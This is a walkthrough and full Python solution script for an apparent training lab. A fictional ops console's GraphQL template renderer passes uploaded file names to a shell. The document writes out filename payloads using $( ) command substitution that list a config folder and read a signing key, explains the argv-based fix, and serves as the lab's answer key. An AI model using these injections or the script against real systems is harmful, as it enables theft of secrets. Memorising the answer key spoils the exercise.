# Walkthrough — Ops console GraphQL: a configuration template from the file library

**Account:** `marcus.chen` (Operator) · **API:** GraphQL `http://127.0.0.1:8480/graphql`, and the NexaOps
**Files** page · **Worker:** `templates-gql-01` (Alpine, `/bin/sh` = BusyBox ash)

**Insane — the chain:**

| Step | Through | Needs | Gives |
|---|---|---|---|
| 1. Find the field | GraphQL introspection | the operator's key | `renderConfigTemplate(documentId, host)` and where templates come from |
| 2. Store a template | normal pages: **Files → Operations → Upload** (another channel) | a file — and its name | a library document, under the name your browser sent |
| 3. Find its document id | normal pages: the file's download link on **Files** | — | the `documentId` |
| 4. Render it | GraphQL `renderConfigTemplate` (the key step) | the id and a managed host | the rendered file, or the renderer's error |
| 5. Name the file with a command | Files upload, then `renderConfigTemplate` | a name without `/` | the conf listing, then the signing key in sed's error |

Techniques: **second-order injection** (the file name is stored by an upload on the normal pages and used by a later
GraphQL call) and **file-based injection** (the command arrives as an uploaded file's name, not as an argument).

## 1. Find the field

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # marcus.chen's key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
             --data-binary @- "$NX/graphql"; echo; }
   ```

2. No console page renders configuration templates. The schema does:

   ```bash
   gql <<'EOF'
   {"query": "{ __type(name: \"Query\") { fields { name description args { name description } } } }"}
   EOF
   ```

   `renderConfigTemplate(documentId: ID!, host: String!)` — "Render a configuration template for a managed host.
   Templates come from the file library (Files → Operations or Network): upload them there, as .tmpl or .conf
   files with {{host}}, {{fqdn}} and {{site}} placeholders."

## 2. Store a template and render it

3. Make a template and upload it on **Files → Operations → Upload**:

   ```bash
   printf 'server {\n  server_name {{fqdn}};\n  # {{host}} at {{site}}\n}\n' > nginx-site.tmpl
   ```

   The file appears in the list; its download link is `/files/<id>/download` — hover it, or open the page source.
   That number is the `documentId`.

4. ```bash
   gql <<'EOF'
   {"query": "query($d: ID!, $h: String!) { renderConfigTemplate(documentId: $d, host: $h) { template output exitCode } }",
    "variables": {"d": "17", "h": "app-01"}}
   EOF
   ```

   ```json
   {"template": "nginx-site.tmpl", "exitCode": 0,
    "output": "server {\n  server_name app-01.nexaops.internal;\n  # app-01 at FRA1\n}\n"}
   ```

   A document in the Media folder, an unknown id or an unknown host is refused before anything renders.

## 3. What did you choose that the renderer uses?

5. The text of the template is only filled in. But the reply echoes `template` — the file's name, exactly as your
   browser sent it. The library keeps it, minus any directory part (`library.client_filename()`): everything else,
   `$`, `(`, `&` included. Copy the template under a name with a variable in it, upload that file and render it:

   ```bash
   cp nginx-site.tmpl 't$HOME.tmpl'
   ```

   ```json
   {"template": "t$HOME.tmpl", "exitCode": 1,
    "output": "sed: templates/t/srv/agent.tmpl: No such file or directory\n"}
   ```

   `$HOME` was expanded: the name reached a shell command line — `sed …  "templates/<name>"` — and a BusyBox
   `sed:` message says which shell. Between double quotes, `$VAR` and `$( )` still expand.

## 4. Execute the objective

6. A name cannot hold a `/` (the library drops directories, and no file system allows one in a name), so list
   the configuration folder from inside it:

   ```bash
   cp nginx-site.tmpl 't$(ls conf).tmpl'
   ```

   Upload, render:

   ```
   sed: templates/trender.conf
   template-signing.key.tmpl: No such file or directory
   ```

7. Change into the folder inside the substitution and read the key:

   ```bash
   cp nginx-site.tmpl 't$(cd conf&&cat template-signing.key).tmpl'
   ```

   Upload, render:

   ```
   sed: templates/ttpk-0b1a334ebccf61e4e3f2173e.tmpl: No such file or directory
   ```

   `tpk-0b1a334ebccf61e4e3f2173e` is the template signing key (yours differs: it is rotated on every reset). Delete
   your uploads on the Files page afterwards.

The rendering request as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"query($d: ID!, $h: String!) { renderConfigTemplate(documentId: $d, host: $h) { template output exitCode } }","variables":{"d":"19","h":"app-01"}}
```

## Why it works

The upload stores whatever name the browser sends, minus a directory. Much later, `renderConfigTemplate` reads
the document and sends its name and text to `templates-gql-01`, which writes the text to `templates/<name>` and
runs `sed -e "s/{{host}}/app-01/g" … "templates/<name>"` with `/bin/sh -c`. The double quotes keep spaces
together but do not stop expansion: BusyBox ash runs `$(cd conf&&cat template-signing.key)` and pastes its output
into the path, and sed's "No such file" message carries it back. Nothing in the GraphQL request is unusual — the
command was stored by another channel, as a file name. Keeping the field off the console's pages hid it from
nobody who asks the schema.

## How completion is detected

The worker knows the signing key it generated at the last reset. The Academy marks the lab solved when a
`renderConfigTemplate` reply (`templates.render`) from `templates-gql-01` contains that key, in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `nginx-site.tmpl` still renders.
3. `t$HOME.tmpl` and `t$(ls conf).tmpl` render like any other template: the reply shows the name, and the output
   is the rendered file. No shell sees the name.

## Why the fix works

```python
path = ctx.path("templates", f"doc-{req['documentId']}.tmpl")    # a name the agent chooses
path.write_text(req["content"], "utf-8")
argv = ["sed", "-e", "s/{{host}}/app-01/g", ..., "templates/doc-19.tmpl"]
res = ctx.run(argv)                                               # execve(): no command line at all
```

The agent stores the template under a name it generates and runs sed from an argument vector, so the library's
name is only shown back as text. A file name is input like any other — chosen by whoever uploaded the file, and
just as untrusted when another feature reads it a week later.

## Solution script

`solve.py` (Python 3, standard library only) does every step above: it signs in through the login page, copies the
key from My account, finds `renderConfigTemplate` by introspection, uploads templates on the Files page like a
browser (with the page's CSRF token), reads their document ids from the Files page, renders a normal template,
lists the conf folder and reads the signing key through file names, and deletes its uploads. Run it with
`python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 62 solution: a configuration template whose file library name the renderer runs.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen through the login page and copies the API key from My account. Introspection shows
renderConfigTemplate(documentId, host), which renders a template from the file library; the console never calls
it. The script uploads templates on the Files page like a browser — the library keeps the browser's file name,
minus any directory — reads their document ids from the Files page and renders them. The renderer pastes the
stored name between double quotes into a BusyBox ash command line, so a $( ) in the name runs and sed's error
shows its output: first the conf folder, then the template signing key. Finally it deletes its uploads.
Standard library only.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
USER, HOST = "marcus.chen", "app-01"
TEMPLATE = b"# managed by NexaOps\nserver_name {{fqdn}};\n# {{host}} at {{site}}\n"
RENDER = ("query($d: ID!, $h: String!) { renderConfigTemplate(documentId: $d, host: $h) "
          "{ template output exitCode } }")


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


class Browser:
    """A signed-in NexaOps session (cookie jar), used the way a browser uses the pages."""

    def __init__(self, base: str):
        self.base = base
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        token = self.token(self.get("/login"))
        form = urllib.parse.urlencode({"username": USER, "password": PASSWORD, "csrf_token": token}).encode()
        self.opener.open(f"{base}/login", data=form, timeout=30)
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', self.get("/account"))
        if not match:
            fail(f"could not sign in as {USER}")
        self.key = match.group(1)

    def get(self, path: str) -> str:
        return self.opener.open(self.base + path, timeout=30).read().decode("utf-8", "replace")

    @staticmethod
    def token(page: str) -> str:
        return next(g for g in CSRF.search(page).groups() if g)

    def upload(self, name: str, content: bytes) -> int:
        """Files → Operations → Upload, then the new document's id from the Files page."""
        token = self.token(self.get("/files?folder=Operations"))
        boundary = uuid.uuid4().hex
        parts = [f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"\r\n\r\n{value}\r\n'.encode()
                 for field, value in (("csrf_token", token), ("folder", "Operations"), ("description", "nginx site"))]
        parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="{name}"\r\n'
                     "Content-Type: text/plain\r\n\r\n".encode() + content + b"\r\n")
        body = b"".join(parts) + f"--{boundary}--\r\n".encode()
        request = urllib.request.Request(f"{self.base}/files/upload", data=body, method="POST",
                                         headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
        page = self.opener.open(request, timeout=30).read().decode("utf-8", "replace")
        ids = [int(doc) for doc, shown in re.findall(r'href="/files/(\d+)/download">([^<]*)</a>', page)
               if html.unescape(shown) == name]
        if not ids:
            fail(f"upload of {name!r} refused")
        return max(ids)

    def delete(self, doc: int) -> None:
        token = self.token(self.get("/files?folder=Operations"))
        self.opener.open(f"{self.base}/files/{doc}/delete",
                         data=urllib.parse.urlencode({"csrf_token": token}).encode(), timeout=30)


def graphql(base: str, key: str, query: str, variables: dict | None = None):
    """POST /graphql. Returns (data, first error message or None)."""
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    request = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            reply = json.loads(response.read())
    except urllib.error.HTTPError as exc:
        reply = json.loads(exc.read() or b"{}")
    errors = reply.get("errors") or ([reply["error"]] if isinstance(reply.get("error"), dict) else [])
    return reply.get("data"), (errors[0].get("message") if errors else None)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    browser = Browser(base)
    print(f"[+] signed in as {USER}; API key copied from My account")

    # 1. The way in: a field in the schema that the console never calls.
    data, error = graphql(base, browser.key, '{ __type(name: "Query") { fields { name description } } }')
    if error:
        fail(f"introspection refused: {error}")
    field = next((f for f in data["__type"]["fields"] if f["name"] == "renderConfigTemplate"), None)
    if field is None:
        fail("renderConfigTemplate is not in the schema")
    print(f"[+] renderConfigTemplate: {field['description']}")

    uploads: list[int] = []

    def render(name: str) -> dict:
        doc = browser.upload(name, TEMPLATE)
        uploads.append(doc)
        data, error = graphql(base, browser.key, RENDER, {"d": str(doc), "h": HOST})
        if error:
            fail(f"renderConfigTemplate refused: {error}")
        return {"doc": doc, **data["renderConfigTemplate"]}

    try:
        # 2. A normal template from the Files page, rendered for a host.
        result = render("nginx-site-review.tmpl")
        print(f"[+] document {result['doc']} rendered for {HOST}: {result['output'].splitlines()[1]!r}")

        # 3. The library keeps the browser's file name; the renderer runs it through the shell.
        result = render("t$(ls conf).tmpl")
        names = re.findall(r"[\w.-]+\.(?:key|conf)", result["output"])
        print(f"[+] document {result['doc']} ('t$(ls conf).tmpl'): {result['output'].strip()!r}")
        key_file = next((name for name in names if name.endswith(".key")), None)
        if key_file is None:
            fail("no key file in conf")

        # 4. A name cannot hold a / (the library drops directories), so change into conf first.
        result = render(f"t$(cd conf&&cat {key_file}).tmpl")
        match = re.search(r"tpk-[0-9a-f]{24}", result["output"])
        if match is None:
            fail(f"no key in the rendering: {result['output'].strip()!r}")
        print(f"[+] template signing key: {match.group(0)}")
    finally:
        for doc in uploads:                                # leave the library as it was
            browser.delete(doc)


if __name__ == "__main__":
    main()
```
